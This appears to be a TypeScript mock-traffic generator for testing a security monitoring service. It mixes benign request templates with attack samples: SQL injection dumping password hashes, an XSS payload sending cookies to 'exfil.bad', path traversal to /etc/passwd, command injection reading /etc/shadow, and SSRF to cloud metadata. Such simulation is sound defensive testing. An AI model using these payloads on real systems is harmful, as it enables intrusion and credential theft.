import { IncomingTrafficPayload } from '../types';
import { trafficService } from './traffic.service';

const BENIGN_TEMPLATES: Array<() => IncomingTrafficPayload> = [
  () => ({
    sourceIp: `104.28.${Math.floor(10 + Math.random() * 200)}.${Math.floor(2 + Math.random() * 250)}`,
    geoCountry: 'US',
    userAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36',
    requestMethod: 'GET',
    urlAccessed: '/api/v1/products',
    queryParams: `category=security&page=${Math.floor(1 + Math.random() * 5)}`,
    responseStatus: 200,
    responseTimeMs: Math.floor(18 + Math.random() * 45),
  }),
  () => ({
    sourceIp: `172.67.${Math.floor(10 + Math.random() * 200)}.${Math.floor(2 + Math.random() * 250)}`,
    geoCountry: 'GB',
    userAgent: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15',
    requestMethod: 'GET',
    urlAccessed: '/api/v1/analytics/health',
    queryParams: '',
    responseStatus: 200,
    responseTimeMs: Math.floor(12 + Math.random() * 25),
  }),
  () => ({
    sourceIp: `154.21.${Math.floor(10 + Math.random() * 200)}.${Math.floor(2 + Math.random() * 250)}`,
    geoCountry: 'DE',
    userAgent: 'Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/126.0',
    requestMethod: 'POST',
    urlAccessed: '/api/v1/orders/checkout',
    queryParams: 'currency=USD',
    responseStatus: 201,
    responseTimeMs: Math.floor(35 + Math.random() * 60),
  }),
];

const ATTACK_TEMPLATES: Array<() => IncomingTrafficPayload> = [
  () => ({
    sourceIp: '185.220.101.45',
    geoCountry: 'RU',
    userAgent: 'sqlmap/1.8.4#stable (https://sqlmap.org)',
    requestMethod: 'GET',
    urlAccessed: '/api/v1/users/profile',
    queryParams: "id=1' UNION SELECT username,password_hash FROM Users--",
    responseStatus: 403,
    responseTimeMs: 11,
  }),
  () => ({
    sourceIp: '45.155.205.91',
    geoCountry: 'NL',
    userAgent: 'Mozilla/5.0 (X11; Ubuntu; Linux x86_64) Firefox/125.0',
    requestMethod: 'POST',
    urlAccessed: '/api/v1/comments',
    queryParams: 'body=<script>fetch("https://exfil.bad/?t="+document.cookie)</script>',
    responseStatus: 403,
    responseTimeMs: 14,
  }),
  () => ({
    sourceIp: '193.142.146.38',
    geoCountry: 'DE',
    userAgent: 'python-requests/2.32.3',
    requestMethod: 'POST',
    urlAccessed: '/api/v1/auth/login',
    queryParams: `attempt=${Math.floor(6 + Math.random() * 14)}`,
    responseStatus: 401,
    responseTimeMs: 21,
  }),
  () => ({
    sourceIp: '91.132.147.210',
    geoCountry: 'FR',
    userAgent: 'curl/8.7.1',
    requestMethod: 'GET',
    urlAccessed: '/api/v1/files/export',
    queryParams: 'path=../../../../etc/passwd',
    responseStatus: 403,
    responseTimeMs: 9,
  }),
  () => ({
    sourceIp: '103.145.13.88',
    geoCountry: 'SG',
    userAgent: 'Go-http-client/2.0',
    requestMethod: 'POST',
    urlAccessed: '/api/v1/diagnostics/ping',
    queryParams: 'target=127.0.0.1;cat /etc/shadow',
    responseStatus: 403,
    responseTimeMs: 13,
  }),
  () => ({
    sourceIp: '198.51.100.44',
    geoCountry: 'CN',
    userAgent: 'Nuclei - Open-source project',
    requestMethod: 'GET',
    urlAccessed: '/api/v1/proxy/fetch',
    queryParams: 'debug=true&url=http://169.254.169.254/latest/meta-data/',
    responseStatus: 403,
    responseTimeMs: 16,
  }),
  () => ({
    sourceIp: '45.95.147.200',
    geoCountry: 'UA',
    userAgent: 'Scrapy/2.11.2 (+https://scrapy.org)',
    requestMethod: 'GET',
    urlAccessed: '/api/v1/catalog/items',
    queryParams: `offset=${Math.floor(1000 + Math.random() * 9000)}`,
    responseStatus: 429,
    responseTimeMs: 7,
  }),
];

export const mockGeneratorService = {
  async simulateTrafficBatch(count = 12, attackRatio = 0.45) {
    const safeCount = Math.min(50, Math.max(1, count));
    const results = [];

    for (let i = 0; i < safeCount; i += 1) {
      const isAttack = Math.random() < attackRatio;
      const pool = isAttack ? ATTACK_TEMPLATES : BENIGN_TEMPLATES;
      const template = pool[Math.floor(Math.random() * pool.length)];
      const ingested = await trafficService.ingestTrafficLog(template());
      results.push(ingested.log);
    }

    return results;
  },
};
